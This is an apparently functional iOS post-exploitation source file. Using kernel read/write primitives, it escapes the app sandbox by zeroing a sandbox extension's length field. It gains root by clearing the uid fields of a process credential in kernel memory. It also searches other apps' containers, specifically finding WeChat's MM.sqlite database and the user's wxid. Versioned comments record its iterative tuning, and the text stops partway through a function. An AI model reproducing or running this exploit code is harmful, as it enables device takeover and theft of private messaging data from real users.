#import "bridging_header.h"

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <signal.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
        [handle synchronizeFile];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

#pragma mark - Kernel command mode

static NSString *gRCDemoCommand = nil;

void RemoteCallSetCommand(NSString *command)
{
    gRCDemoCommand = [command copy];
}

void RemoteCallLog(NSString *line)
{
    DemoLog(line);
}

static NSArray<NSString *> *RCDemoTokens(NSString *line)
{
    NSMutableArray *tokens = [NSMutableArray array];
    for (NSString *p in [line componentsSeparatedByCharactersInSet:
            NSCharacterSet.whitespaceCharacterSet]) {
        if (p.length) [tokens addObject:p];
    }
    return tokens;
}

static NSString *RCDemoHexDump(const uint8_t *bytes, size_t size,
                               uint64_t base)
{
    NSMutableString *s = [NSMutableString string];
    for (size_t off = 0; off < size; off += 16) {
        [s appendFormat:@"%016llx  ", base + off];
        for (size_t i = 0; i < 16; i++) {
            if (off + i < size) [s appendFormat:@"%02x ", bytes[off + i]];
            else [s appendString:@"   "];
        }
        [s appendString:@" |"];
        for (size_t i = 0; i < 16 && off + i < size; i++) {
            uint8_t c = bytes[off + i];
            [s appendFormat:@"%c", (c >= 0x20 && c < 0x7f) ? c : '.'];
        }
        [s appendString:@"|\n"];
    }
    return s;
}

static NSData *RCDemoParseHex(NSString *hex)
{
    NSMutableData *d = [NSMutableData data];
    const char *s = hex.UTF8String;
    size_t n = strlen(s);
    if (!n || n % 2) return nil;
    for (size_t i = 0; i < n; i += 2) {
        unsigned v = 0;
        if (sscanf(s + i, "%2x", &v) != 1) return nil;
        uint8_t b = (uint8_t)v;
        [d appendBytes:&b length:1];
    }
    return d;
}

// ---- Progress log: every step appends and fsyncs Documents/rc-progress.txt
// so that if the device panics the last line names the exact failing step.

// v21: when the sandbox is wide, progress lines are ALSO appended to this
// file inside the DSH container tmp, where the Bot's own shell can read them
// (the Demo container itself is invisible to the Bot).
static NSString *gRCMirrorPath;

static void RCProgress(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void RCProgress(NSString *format, ...)
{
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    NSString *full = [line stringByAppendingString:@"\n"];
    const char *s = full.UTF8String;
    size_t len = s ? strlen(s) : 0;
    NSArray<NSString *> *paths = gRCMirrorPath.length ?
        @[[NSHomeDirectory() stringByAppendingPathComponent:
              @"Documents/rc-progress.txt"], gRCMirrorPath] :
        @[[NSHomeDirectory() stringByAppendingPathComponent:
              @"Documents/rc-progress.txt"]];
    for (NSString *path in paths) {
        int fd = open(path.fileSystemRepresentation,
                      O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (fd < 0) continue;
        size_t off = 0;
        while (off < len) {
            ssize_t n = write(fd, s + off, len - off);
            if (n <= 0) break;
            off += (size_t)n;
        }
        fsync(fd);
        close(fd);
    }
}

// v19: process-resolution diagnostics land in rc-progress.txt so a failed
// lookup survives even if the device panics later.
static void RCDiagToProgress(const char *message)
{
    if (!message) return;
    RCProgress(@"diag %s", message);
}

static BOOL RCWriteFile(NSString *path, NSString *text)
{
    int fd = open(path.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return NO;
    const char *s = text.UTF8String;
    size_t len = s ? strlen(s) : 0, off = 0;
    while (off < len) {
        ssize_t n = write(fd, s + off, len - off);
        if (n <= 0) break;
        off += (size_t)n;
    }
    fsync(fd);
    close(fd);
    return off == len;
}

// ---- SBX: sandbox escape (iOS 27 sandbox kext layout, after FilzaJailed27 sandbox_token.m)

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static const char *const kRCSbxClass = "com.apple.app-sandbox.read-write";
static const uint64_t kRCSbxSetOffset = 0x10;
static const uint64_t kRCSbxExtTypeOffset = 0x36;
static const uint64_t kRCSbxExtPathOffset = 0x40;
static const uint64_t kRCSbxExtLengthOffset = 0x48;
static const unsigned kRCSbxBucketCount = 9;

static unsigned gRCSbxReadFailures;
static NSString *gRCSbxLastReadError;

static BOOL RCSbxRead(uint64_t address, void *out, size_t size)
{
    if (!address) return NO;
    int status = krw_kreadbuf(address, out, size);
    if (status == KRWStatusOK) return YES;
    gRCSbxReadFailures++;
    NSString *why = krw_last_error();
    gRCSbxLastReadError = why.length ? why :
        [NSString stringWithFormat:@"status %d", status];
    return NO;
}

static uint64_t RCSbxPointer(uint64_t address)
{
    uint64_t raw = 0;
    if (!RCSbxRead(address, &raw, sizeof raw)) return 0;
    return RCDuoWorkerCanonicalizePointer(raw);
}

// v19: double-read a kernel pointer and require agreement, so a stale
// bulk-read window cannot silently zero out proc_ro or the ucred pointer.
static uint64_t RCSbxPointerStable(uint64_t address)
{
    uint64_t a = 0, b = 0, c = 0;
    if (!RCSbxRead(address, &a, sizeof a)) return 0;
    if (!RCSbxRead(address, &b, sizeof b)) return RCDuoWorkerCanonicalizePointer(a);
    if (a == b) return RCDuoWorkerCanonicalizePointer(a);
    if (!RCSbxRead(address, &c, sizeof c)) return RCDuoWorkerCanonicalizePointer(b);
    if (c == a) return RCDuoWorkerCanonicalizePointer(a);
    if (c == b) return RCDuoWorkerCanonicalizePointer(b);
    RCProgress(@"unstable pointer addr=0x%llx a=0x%llx b=0x%llx c=0x%llx",
               address, a, b, c);
    return RCDuoWorkerCanonicalizePointer(b);
}

static BOOL RCPlausibleHeapPointer(uint64_t p)
{
    return (p & 0xffff000000000000ULL) == 0xffff000000000000ULL &&
           p >= 0xffffffc000000000ULL && p < 0xfffffff000000000ULL;
}

typedef struct {
    uint64_t extension;
    uint64_t lengthAddress;
    char path[1024];
} RCExtRecord;

typedef struct {
    uint64_t proc, ro, cred, label, sandbox, set;
    uint32_t labelOffset;
    int matchCount;
    RCExtRecord first;
} RCSbxLocation;

// Walk the extension set: 9 class buckets, class node -> extension list.
// Extension: +0x00 next, +0x36 type (0 = file), +0x40 path ptr/length,
// +0x48 length (cleared to widen).
static int RCCollectExtensions(uint64_t set, const char *needle, BOOL exact,
                               RCExtRecord *records, int maxRecords,
                               NSMutableString *out, NSString *tag, BOOL verbose)
{
    int matches = 0;
    int printed = 0;
    unsigned scanned = 0;
    unsigned nodes = 0;
    unsigned bucketHeads = 0;
    unsigned readFailuresBefore = gRCSbxReadFailures;
    size_t needleLength = needle ? strlen(needle) : 0;
    for (unsigned bucket = 0; bucket < kRCSbxBucketCount; bucket++) {
        uint64_t node = RCSbxPointer(set + 8 * bucket);
        if (node) bucketHeads++;
        for (unsigned n = 0; node && n < 256; n++) {
            if (!RCPlausibleHeapPointer(node)) break;
            nodes++;
            uint64_t extension = RCSbxPointer(node + 0x08);
            for (unsigned e = 0; extension && e < 4096; e++) {
                if (!RCPlausibleHeapPointer(extension)) break;
                uint8_t type = 0xff;
                uint64_t fields[2] = {0, 0};
                if (!RCSbxRead(extension + kRCSbxExtTypeOffset, &type, 1) ||
                    !RCSbxRead(extension + kRCSbxExtPathOffset, fields,
                               sizeof fields))
                    break;
                uint64_t stored = RCDuoWorkerCanonicalizePointer(fields[0]);
                uint64_t plen = fields[1];
                if (type == 0 && stored && plen > 1 && plen < 1024) {
                    char path[1024] = {0};
                    if (RCSbxRead(stored, path, (size_t)plen)) {
                        scanned++;
                        if (verbose && printed < 24) {
                            uint64_t len = 0;
                            RCSbxRead(extension + kRCSbxExtLengthOffset, &len, 8);
                            [out appendFormat:
                                @"[%@] ext=0x%llx bucket=%u len=0x%llx path=%s\n",
                                tag, extension, bucket, len, path];
                            printed++;
                        }
                        BOOL match = NO;
                        if (needleLength) {
                            if (exact) match = strcmp(path, needle) == 0;
                            else match = strncmp(path, needle, needleLength) == 0;
                        }
                        if (match) {
                            if (records && matches < maxRecords) {
                                records[matches].extension = extension;
                                records[matches].lengthAddress =
                                    extension + kRCSbxExtLengthOffset;
                                snprintf(records[matches].path,
                                         sizeof records[matches].path, "%s",
                                         path);
                            }
                            matches++;
                        }
                    }
                }
                extension = RCSbxPointer(extension);
            }
            node = RCSbxPointer(node);
        }
    }
    if (verbose)
        [out appendFormat:
            @"[%@] set=0x%llx bucket_heads=%u nodes=%u file_extensions=%u matches=%d readfail=%u err=%@\n",
            tag, set, bucketHeads, nodes, scanned, matches,
            gRCSbxReadFailures - readFailuresBefore,
            gRCSbxLastReadError ?: @"-"];
    return matches;
}

// Try every cr_label candidate offset. Accept an offset only when its sandbox
// extension set contains a record whose stored path matches `needle`.
static BOOL RCLocateSandbox(uint64_t cred, const char *needle, BOOL exact,
                            RCSbxLocation *loc, NSMutableString *out,
                            NSString *tag)
{
    static const uint32_t kLabelOffsets[] = {
        0x78, 0x80, 0x88, 0x70, 0x90, 0x98, 0xA0, 0xA8, 0xB0, 0xB8, 0xC0
    };
    memset(loc, 0, sizeof *loc);
    loc->cred = cred;
    BOOL dumped = NO;
    for (size_t i = 0; i < sizeof kLabelOffsets / sizeof kLabelOffsets[0]; i++) {
        uint32_t off = kLabelOffsets[i];
        uint64_t label = RCSbxPointer(cred + off);
        if (!label) continue;
        if ((label & 0xffff000000000000ULL) != 0xffff000000000000ULL ||
            label < 0xffffffc000000000ULL || label >= 0xfffffff000000000ULL) {
            [out appendFormat:@"[%@] cr_label+0x%x=0x%llx rejected\n",
                tag, off, label];
            continue;
        }
        uint64_t sandbox = RCSbxPointer(label + 0x10);
        if (!RCPlausibleHeapPointer(sandbox)) {
            [out appendFormat:
                @"[%@] cr_label+0x%x label=0x%llx sandbox=0x%llx rejected\n",
                tag, off, label, sandbox];
            continue;
        }
        uint64_t set = RCSbxPointer(sandbox + kRCSbxSetOffset);
        if (!RCPlausibleHeapPointer(set)) {
            [out appendFormat:
                @"[%@] cr_label+0x%x label=0x%llx sandbox=0x%llx set=0x%llx rejected\n",
                tag, off, label, sandbox, set];
            continue;
        }
        RCExtRecord records[4] = {0};
        int matches = RCCollectExtensions(set, needle, exact, records, 4, out,
                                          tag, NO);
        [out appendFormat:
            @"[%@] cr_label+0x%x label=0x%llx sandbox=0x%llx set=0x%llx matches=%d\n",
            tag, off, label, sandbox, set, matches];
        if (matches > 0) {
            loc->label = label;
            loc->sandbox = sandbox;
            loc->set = set;
            loc->labelOffset = off;
            loc->matchCount = matches;
            loc->first = records[0];
            return YES;
        }
        if (!dumped) {
            dumped = YES;
            RCCollectExtensions(set, NULL, NO, NULL, 0, out, tag, YES);
        }
    }
    [out appendFormat:@"[%@] locate failed readfail_total=%u last_err=%@\n",
        tag, gRCSbxReadFailures, gRCSbxLastReadError ?: @"-"];
    return NO;
}

// Clear the extension path length with the zero carrier only. The unsigned-max
// carrier treats target-0x1f0 as an object and reads neighbouring heap memory,
// which faults on a differently tagged MTE allocation; the zero carrier touches
// exactly the target eight bytes. Same guard as the official ClearLength.
static BOOL RCClearLength(uint64_t extension, NSMutableString *out,
                          NSString *tag)
{
    const uint64_t address = extension + kRCSbxExtLengthOffset;
    RCProgress(@"clear-begin %@ ext=0x%llx addr=0x%llx", tag, extension, address);
    int st = krw_kzero64(address);
    uint64_t check = ~0ULL;
    for (int attempt = 0; attempt < 5; ++attempt) {
        if (attempt > 0) usleep(900 * 1000);
        if (!RCSbxRead(address, &check, sizeof check)) {
            [out appendFormat:@"[RC] %@ length readback failed\n", tag];
            RCProgress(@"clear-fail %@ readback", tag);
            return NO;
        }
        if (check == 0) break;
        RCProgress(@"clear-retry %@ attempt=%d readback=0x%llx", tag, attempt,
                   check);
        if (attempt == 1) {
            int tagging = 0;
            size_t size = sizeof tagging;
            sysctlbyname("hw.optional.arm.FEAT_MTE", &tagging, &size, NULL, 0);
            const uint64_t zero = 0;
            st = tagging ? krw_kzero64(address)
                         : krw_kwritebuf(address, &zero, sizeof zero);
            [out appendFormat:@"[RC] %@ MTE=%d retry status=%d\n", tag, tagging,
                st];
            RCProgress(@"clear-mte %@ mte=%d st=%d", tag, tagging, st);
        } else if (attempt > 1) {
            st = krw_kzero64(address);
        }
    }
    [out appendFormat:@"[RC] %@ len clear kzero64=%d readback=0x%llx %@\n",
        tag, st, check, check == 0 ? @"OK" : @"FAIL"];
    RCProgress(@"clear-done %@ st=%d readback=0x%llx", tag, st, check);
    return check == 0;
}

static int RCSbxConsumeSavedTokens(NSMutableString *out)
{
    NSString *path = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/rc-tokens.txt"];
    NSString *text = [NSString stringWithContentsOfFile:path
        encoding:NSUTF8StringEncoding error:NULL];
    if (!text.length) return 0;
    int count = 0;
    for (NSString *line in [text componentsSeparatedByCharactersInSet:
            NSCharacterSet.newlineCharacterSet]) {
        if (!line.length) continue;
        NSRange tab = [line rangeOfString:@"\t"];
        NSString *token = tab.location == NSNotFound ? line :
            [line substringFromIndex:tab.location + 1];
        if (!token.length) continue;
        int64_t h = sandbox_extension_consume(token.UTF8String);
        [out appendFormat:@"[RC] saved token consume handle=%lld\n",
            (long long)h];
        if (h >= 0) count++;
    }
    return count;
}

// v18: iOS 27 denies file-read-data on
// .com.apple.mobile_container_manager.metadata.plist even inside our own
// container (EPERM), so identify containers by marker files instead.
static NSString *RCFindContainerWithMarker(NSString *relativeMarker)
{
    NSString *apps = @"/private/var/mobile/Containers/Data/Application";
    NSArray<NSString *> *dirs = [NSFileManager.defaultManager
        contentsOfDirectoryAtPath:apps error:NULL];
    for (NSString *name in dirs) {
        NSString *dir = [apps stringByAppendingPathComponent:name];
        if ([NSFileManager.defaultManager fileExistsAtPath:
                [dir stringByAppendingPathComponent:relativeMarker]])
            return dir;
    }
    return nil;
}

static NSString *RCDshContainerDir(void)
{
    NSString *found = RCFindContainerWithMarker(@"tmp/dsh_pid.txt");
    if (found.length) return found;
    NSString *known = @"/private/var/mobile/Containers/Data/Application/"
        @"041DACA2-4CE2-4E2E-B8AC-191278A3D6F1";
    if ([NSFileManager.defaultManager fileExistsAtPath:known]) return known;
    return nil;
}

static void RCSbxListDir(NSMutableString *out, NSString *dir, NSUInteger limit)
{
    NSFileManager *fm = NSFileManager.defaultManager;
    NSError *error = nil;
    NSArray<NSString *> *names = [fm contentsOfDirectoryAtPath:dir error:&error];
    if (!names) {
        [out appendFormat:@"[SBX] ls %@ FAILED: %@\n", dir,
            error.localizedDescription ?: @"unknown"];
        return;
    }
    NSArray<NSString *> *sorted =
        [names sortedArrayUsingSelector:@selector(compare:)];
    [out appendFormat:@"[SBX] ls %@ (%lu)\n", dir, (unsigned long)sorted.count];
    NSUInteger shown = 0;
    for (NSString *name in sorted) {
        if (shown++ >= limit) {
            [out appendFormat:@"[SBX]   ... %lu more\n",
                (unsigned long)(sorted.count - limit)];
            break;
        }
        NSDictionary *attrs = [fm attributesOfItemAtPath:
            [dir stringByAppendingPathComponent:name] error:NULL];
        BOOL isDir = [attrs[NSFileType] isEqual:NSFileTypeDirectory];
        [out appendFormat:@"[SBX]   %@ %@ %llu\n", isDir ? @"d" : @"-",
            name, [attrs[NSFileSize] unsignedLongLongValue]];
    }
}

static void RCSbxProbe(NSMutableString *out, NSString *tag)
{
    NSFileManager *fm = NSFileManager.defaultManager;
    NSError *error = nil;
    NSString *library = @"/private/var/mobile/Library";
    NSArray *items = [fm contentsOfDirectoryAtPath:library error:&error];
    [out appendFormat:@"[SBX %@] %@: %@\n", tag, library,
        items ? [NSString stringWithFormat:@"OK %lu entries",
                    (unsigned long)items.count] :
                [NSString stringWithFormat:@"DENIED %@",
                    error.localizedDescription ?: @"?"]];

    NSString *apps = @"/private/var/mobile/Containers/Data/Application";
    NSArray<NSString *> *dirs = [fm contentsOfDirectoryAtPath:apps error:NULL];
    [out appendFormat:@"[SBX %@] containers=%lu\n", tag,
        (unsigned long)dirs.count];
    if (!dirs.count) return;

    // v18: metadata plist read is EPERM under sandbox; find WeChat by its
    // Documents/<wxid>/MM.sqlite layout instead.
    NSString *wechat = nil;
    for (NSString *name in dirs) {
        NSString *dir = [apps stringByAppendingPathComponent:name];
        NSString *docs = [dir stringByAppendingPathComponent:@"Documents"];
        NSArray<NSString *> *subs = [fm contentsOfDirectoryAtPath:docs
                                                           error:NULL];
        for (NSString *sub in subs) {
            NSString *mm = [[docs stringByAppendingPathComponent:sub]
                stringByAppendingPathComponent:@"MM.sqlite"];
            if ([fm fileExistsAtPath:mm]) {
                wechat = dir;
                [out appendFormat:@"[SBX %@] wechat_wxid=%@\n", tag, sub];
                break;
            }
        }
        if (wechat) break;
    }
    if (!wechat) {
        [out appendFormat:@"[SBX %@] com.tencent.xin not found\n", tag];
        return;
    }
    [out appendFormat:@"[SBX %@] wechat=%@\n", tag, wechat];
    RCSbxListDir(out, wechat, 30);
    NSString *docs = [wechat stringByAppendingPathComponent:@"Documents"];
    RCSbxListDir(out, docs, 30);
    NSArray<NSString *> *sub = [fm contentsOfDirectoryAtPath:docs error:NULL];
    NSUInteger shown = 0;
    for (NSString *name in sub) {
        if (shown++ >= 2) {
            [out appendFormat:@"[SBX]   ... %lu more subdirs\n",
                (unsigned long)(sub.count - 2)];
            break;
        }
        RCSbxListDir(out, [docs stringByAppendingPathComponent:name], 40);
    }
}

static void RCSbxProbeAfter(NSMutableString *out)
{
    const char *paths[] = {
        "/private/var/mobile/Library",
        "/private/var/mobile/Containers/Data/Application",
        "/"
    };
    for (size_t i = 0; i < sizeof paths / sizeof paths[0]; i++) {
        errno = 0;
        DIR *d = opendir(paths[i]);
        BOOL ok = d != NULL;
        unsigned n = 0;
        if (d) {
            while (readdir(d)) n++;
            closedir(d);
        }
        [out appendFormat:@"after release opendir %s: %@ entries=%u errno=%d\n",
            paths[i], ok ? @"OK" : @"FAIL", n, errno];
    }
}

// v16: never release the widened own extension or end the bulk session from
// inside the sandbox command.  The official flow only ends the session and
// releases the extension at the very end; keeping both alive lets the root
// and dsh commands run on the fast acknowledged-read path, and the extension
// is reclaimed by the kernel when the process exits.
static NSString *RCSbxRun(KRWInfo info, BOOL dryRun)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# sandbox escape pid=%d uid=%d dry=%d\n",
        getpid(), getuid(), dryRun];
    RCProgress(@"sbx start pid=%d dry=%d", getpid(), dryRun);

    RCSbxConsumeSavedTokens(out);

    char resolved[PATH_MAX];
    NSString *tmp = [NSTemporaryDirectory() stringByStandardizingPath];
    const char *own = realpath(tmp.fileSystemRepresentation, resolved);
    if (!own) own = tmp.fileSystemRepresentation;
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    size_t ownLength = strlen(ownPath);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/')
        ownPath[--ownLength] = 0;

    errno = 0;
    char *ownToken = sandbox_extension_issue_file(kRCSbxClass, ownPath, 0);
    int err = errno;
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    [out appendFormat:@"own %s issue_errno=%d handle=%lld\n", ownPath, err,
        (long long)handle];
    RCProgress(@"sbx own handle=%lld", (long long)handle);
    if (handle < 0) {
        [out appendString:@"FAIL: own container extension refused\n"];
        RCProgress(@"sbx fail own");
        return out;
    }

    uint64_t proc = RCDuoProcForPID(getpid(), info.kernelSlide);
    uint64_t ro = proc ? RCSbxPointer(proc + 0x18) : 0;
    uint64_t backref = ro ? RCSbxPointer(ro) : 0;
    uint64_t cred = ro ? RCSbxPointer(ro + 0x30) : 0;
    [out appendFormat:
        @"proc=0x%llx proc_ro=0x%llx backref=0x%llx ucred=0x%llx\n",
        proc, ro, backref, cred];
    RCProgress(@"sbx proc=0x%llx ro=0x%llx cred=0x%llx", proc, ro, cred);
    if (!cred) {
        [out appendString:@"FAIL: no ucred\n"];
        RCProgress(@"sbx fail cred");
        return out;
    }
    if (backref && backref != proc)
        [out appendFormat:@"WARN proc_ro backref mismatch (0x%llx vs 0x%llx)\n",
            backref, proc];

    RCSbxLocation loc;
    BOOL found = RCLocateSandbox(cred, ownPath, YES, &loc, out, @"SBX");
    if (!found) {
        [out appendString:@"FAIL: extension not found\n"];
        RCProgress(@"sbx fail locate");
        return out;
    }
    uint64_t lenBefore = 0;
    RCSbxRead(loc.first.lengthAddress, &lenBefore, sizeof lenBefore);
    [out appendFormat:
        @"located labelOff=0x%x label=0x%llx sandbox=0x%llx set=0x%llx ext=0x%llx len_addr=0x%llx len_before=0x%llx path=%s\n",
        loc.labelOffset, loc.label, loc.sandbox, loc.set, loc.first.extension,
        loc.first.lengthAddress, lenBefore, loc.first.path];
    if (dryRun) {
        [out appendString:@"DRY: located only, nothing written\n"];
        RCProgress(@"sbx dry done");
        return out;
    }
    if (lenBefore == 0) {
        [out appendString:@"extension length already zero\n"];
    } else if (!RCClearLength(loc.first.extension, out, @"sbx_len")) {
        [out appendString:@"FAIL: length clear\n"];
        RCProgress(@"sbx fail clear");
        return out;
    }

    // v17: the official flow probes right after ClearLength and only issues
    // / and /private/var tokens as a belt-and-braces step; v15/v16 died right
    // at sandbox_extension_consume.  Skip issue/consume entirely and probe.
    RCSbxProbe(out, @"wide");
    RCProgress(@"sbx probe done");
    RCSbxProbeAfter(out);

    NSString *dshDir = RCDshContainerDir();
    [out appendFormat:@"dsh_container=%@\n", dshDir ?: @"not found"];
    if (dshDir.length) {
        // v21: mirror rc-progress into the DSH container tmp (readable by the
        // Bot); truncate it so each run's tail is unambiguous.
        gRCMirrorPath = [[dshDir stringByAppendingPathComponent:@"tmp"]
            stringByAppendingPathComponent:@"rc-dsh.log"];
        RCWriteFile(gRCMirrorPath, @"");
        RCProgress(@"mirror on %@", gRCMirrorPath);
        NSString *dst = [[dshDir stringByAppendingPathComponent:@"tmp"]
            stringByAppendingPathComponent:@"rc-escape.txt"];
        BOOL wrote = RCWriteFile(dst, @"v17 escaped\n");
        [out appendFormat:@"dsh_write %@ ok=%d\n", dst, wrote];
        RCProgress(@"sbx dsh_write=%d", wrote);
    }
    RCProgress(@"sbx done");
    return out;
}

// ---- ROOT: clear uid fields of a credential in place (zero carrier only)

static NSString *RCRootPs(void)
{
    NSMutableString *out = [NSMutableString string];
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0 || len == 0) {
        [out appendFormat:@"ps: size sysctl failed errno=%d\n", errno];
        return out;
    }
    void *buf = malloc(len);
    if (!buf) return out;
    if (sysctl(mib, 4, buf, &len, NULL, 0) != 0) {
        [out appendFormat:@"ps: sysctl failed errno=%d\n", errno];
        free(buf);
        return out;
    }
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    size_t n = len / sizeof(struct kinfo_proc);
    [out appendFormat:@"# ps %zu procs\n", n];
    for (size_t i = 0; i < n; i++) {
        char name[17] = {0};
        memcpy(name, kp[i].kp_proc.p_comm, 16);
        [out appendFormat:@"ps pid=%d uid=%u comm=%s\n",
            kp[i].kp_proc.p_pid,
            (unsigned)kp[i].kp_eproc.e_ucred.cr_uid, name];
    }
    free(buf);
    return out;
}

static int RCZeroU64(uint64_t addr, NSMutableString *out, NSString *tag)
{
    RCProgress(@"zero-begin %@ addr=0x%llx", tag, addr);
    int st = krw_kzero64(addr);
    uint64_t value = ~0ULL;
    for (int attempt = 0; attempt < 5; attempt++) {
        usleep((attempt == 0 ? 900 : 300) * 1000);
        if (!RCSbxRead(addr, &value, sizeof value)) {
            value = ~0ULL;
            break;
        }
        if (value == 0) break;
        [out appendFormat:@"[RC] %@ attempt=%d readback=0x%llx\n",
            tag, attempt + 1, value];
        RCProgress(@"zero-retry %@ attempt=%d readback=0x%llx", tag,
                   attempt + 1, value);
        if (attempt < 4) st = krw_kzero64(addr);
    }
    [out appendFormat:@"[RC] %@ addr=0x%llx kzero64=%d readback=0x%llx %@\n",
        tag, addr, st, value, value == 0 ? @"OK" : @"FAIL"];
    RCProgress(@"zero-done %@ st=%d readback=0x%llx", tag, st, value);
    return value == 0 ? 0 : -1;
}

// Zero only cr_uid/cr_ruid (cred+0x18). cred+0x20 is never written: that
// qword lives in the same heap object and only the zero carrier is safe here.
static void RCActivateRootCred(uint64_t cred, NSMutableString *out,
                               NSString *who)
{
    uint64_t q0 = 0, q1 = 0;
    RCSbxRead(cred + 0x18, &q0, sizeof q0);
    RCSbxRead(cred + 0x20, &q1, sizeof q1);
    [out appendFormat:
        @"[RC] %@ cred=0x%llx before +18=0x%016llx +20=0x%016llx\n",
        who, cred, q0, q1];
    RCProgress(@"%@ uid-before uid=%u ruid=%u svuid=%u", who,
               (uint32_t)(q0 & 0xffffffffULL), (uint32_t)(q0 >> 32),
               (uint32_t)(q1 & 0xffffffffULL));
    if (q0 != 0)
        RCZeroU64(cred + 0x18, out, [who stringByAppendingString:@"_uid"]);
    RCSbxRead(cred + 0x18, &q0, sizeof q0);
    RCSbxRead(cred + 0x20, &q1, sizeof q1);
    [out appendFormat:
        @"[RC] %@ after +18=0x%016llx +20=0x%016llx uid=%u ruid=%u svuid=%u\n",
        who, q0, q1,
        (uint32_t)(q0 & 0xffffffffULL), (uint32_t)(q0 >> 32),
        (uint32_t)(q1 & 0xffffffffULL)];
    RCProgress(@"%@ uid-after uid=%u ruid=%u svuid=%u", who,
               (uint32_t)(q0 & 0xffffffffULL), (uint32_t)(q0 >> 32),
               (uint32_t)(q1 & 0xffffffffULL));
}

static NSString *RCRootRun(KRWInfo info, pid_t target)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# root target=%d self=%d uid=%d euid=%d gid=%d\n",
        target, getpid(), getuid(), geteuid(), getgid()];
    RCProgress(@"root start target=%d", target);
    int saved = RCSbxConsumeSavedTokens(out);
    [out appendFormat:@"saved_tokens_consumed=%d\n", saved];

    uint64_t proc = RCDuoProcForPID(target, info.kernelSlide);
    if (!proc) {
        [out appendFormat:
            @"FAIL: proc %d not found (readfail=%u last=%@)\n", target,
            gRCSbxReadFailures, gRCSbxLastReadError ?: @"-"];
        RCProgress(@"root fail proc");
        return out;
    }
    uint64_t ro = RCSbxPointer(proc + 0x18);
    uint64_t rawCred = 0;
    if (!ro || !RCSbxRead(ro + 0x30, &rawCred, sizeof rawCred)) {
        [out appendString:@"FAIL: proc_ro/ucred unreadable\n"];
        RCProgress(@"root fail cred-read");
        return out;
    }
    uint64_t cred = RCDuoWorkerCanonicalizePointer(rawCred);
    [out appendFormat:
        @"target proc=0x%llx ro=0x%llx cred_raw=0x%llx cred=0x%llx\n",
        proc, ro, rawCred, cred];
    if (!cred) {
        [out appendString:@"FAIL: ucred empty\n"];
        RCProgress(@"root fail cred");
        return out;
    }

    RCActivateRootCred(cred, out, target == getpid() ? @"self" : @"target");

    if (target == getpid()) {
        [out appendFormat:@"after self uid=%d euid=%d gid=%d egid=%d\n",
            getuid(), geteuid(), getgid(), getegid()];
        NSArray<NSString *> *dirs = @[
            @"/private/var/root",
            @"/private/var/mobile/Library",
            @"/private/var/mobile/Containers/Data/Application",
            @"/"
        ];
        for (NSString *dir in dirs) {
            errno = 0;
            DIR *d = opendir(dir.fileSystemRepresentation);
            BOOL ok = d != NULL;
            unsigned n = 0;
            if (d) {
                while (readdir(d)) n++;
                closedir(d);
            }
            [out appendFormat:@"opendir %@: %@ entries=%u errno=%d\n",
                dir, ok ? @"OK" : @"FAIL", n, errno];
        }
    }
    RCProgress(@"root done");
    return out;
}

// ---- DSH: find the DSH process, widen its sandbox extension, clear its uid


// v22: the sandbox-side pid is not a kernel pid and sysctl(KERN_PROC_ALL) is
// denied by the app sandbox (errno 1).  The PID hash table is the one path
// verified on this build (v6 found SpringBoard there; v14 read self's
// proc/cred/label/sandbox/set through it), so the DSH probe now enumerates
// every proc from the hash table, matches comm names (case-insensitive) and
// runs the read-only detail dump on the matches.  NO kernel writes here, and
// the allproc fallback is disabled so the unvalidated list is never touched.
static void RCDshLowerCopy(const char *in, char *out, size_t outSize)
{
    size_t i = 0;
    for (; i + 1 < outSize && in[i]; i++) {
        char c = in[i];
        out[i] = (c >= 'A' && c <= 'Z') ? (char)(c + 32) : c;
    }
    out[i] = 0;
}

// Best-effort, read-only: read the installed app bundles to learn the exact
// CFBundleExecutable of the DSH app.  That executable name is what the kernel
// shows as p_comm (16 bytes), so it becomes the match hint.
static void RCDshBundleHints(NSMutableString *out,
                             NSMutableArray<NSString *> *hints)
{
    NSFileManager *fm = NSFileManager.defaultManager;
    NSString *base = @"/private/var/containers/Bundle/Application";
    NSError *err = nil;
    NSArray<NSString *> *dirs = [fm contentsOfDirectoryAtPath:base error:&err];
